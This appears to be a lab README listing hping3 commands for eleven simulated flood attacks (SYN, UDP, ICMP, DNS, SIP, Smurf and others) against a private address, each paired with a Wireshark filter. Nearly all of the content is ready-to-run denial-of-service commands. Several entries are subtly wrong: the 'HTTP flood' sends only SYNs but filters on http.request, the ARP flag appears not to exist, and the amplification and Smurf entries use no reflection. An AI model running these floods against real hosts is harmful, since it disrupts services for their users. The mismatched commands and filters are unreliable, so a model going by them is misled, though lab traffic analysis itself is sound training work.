# Commands Used

This section contains the commands used to simulate various flood attacks in the laboratory environment using **hping3**, along with the corresponding **Wireshark display filters** used to analyze the generated network traffic.

---

# 1. SYN Flood Attack

### Command

```bash
sudo hping3 -S --flood -p 80 192.168.56.102
```

### Wireshark Display Filter

```text
tcp.flags.syn==1 && tcp.flags.ack==0
```

---

# 2. UDP Flood Attack

### Command

```bash
sudo hping3 --udp --flood -p 80 192.168.56.102
```

### Wireshark Display Filter

```text
udp
```

---

# 3. ICMP Flood Attack

### Command

```bash
sudo hping3 --icmp --flood 192.168.56.102
```

### Wireshark Display Filter

```text
icmp
```

---

# 4. HTTP Flood Attack

### Command

```bash
sudo hping3 -S -p 80 --flood 192.168.56.102
```

### Wireshark Display Filter

```text
http.request
```

---

# 5. DNS Flood Attack

### Command

```bash
sudo hping3 --udp -p 53 --flood 192.168.56.102
```

### Wireshark Display Filter

```text
dns
```

---

# 6. SMTP Flood Attack

### Command

```bash
sudo hping3 -S -p 25 --flood 192.168.56.102
```

### Wireshark Display Filter

```text
smtp
```

---

# 7. ARP Flood Attack

### Command

```bash
sudo hping3 --arp --flood 192.168.56.102
```

### Wireshark Display Filter

```text
arp
```

---

# 8. DNS Amplification Attack (Simulated)

### Command

```bash
sudo hping3 --udp -p 53 --flood 192.168.56.102
```

### Wireshark Display Filter

```text
dns && udp.length > 512
```

---

# 9. NTP Flood Attack

### Command

```bash
sudo hping3 --udp -p 123 --flood 192.168.56.102
```

### Wireshark Display Filter

```text
ntp
```

---

# 10. SIP Flood Attack

### Command

```bash
sudo hping3 -S -p 5060 --flood 192.168.56.102
```

### Wireshark Display Filter

```text
sip
```

---

# 11. SMURF Attack (Simulated)

### Command

```bash
sudo hping3 --icmp --flood 192.168.56.255
```

### Wireshark Display Filter

```text
icmp
```

---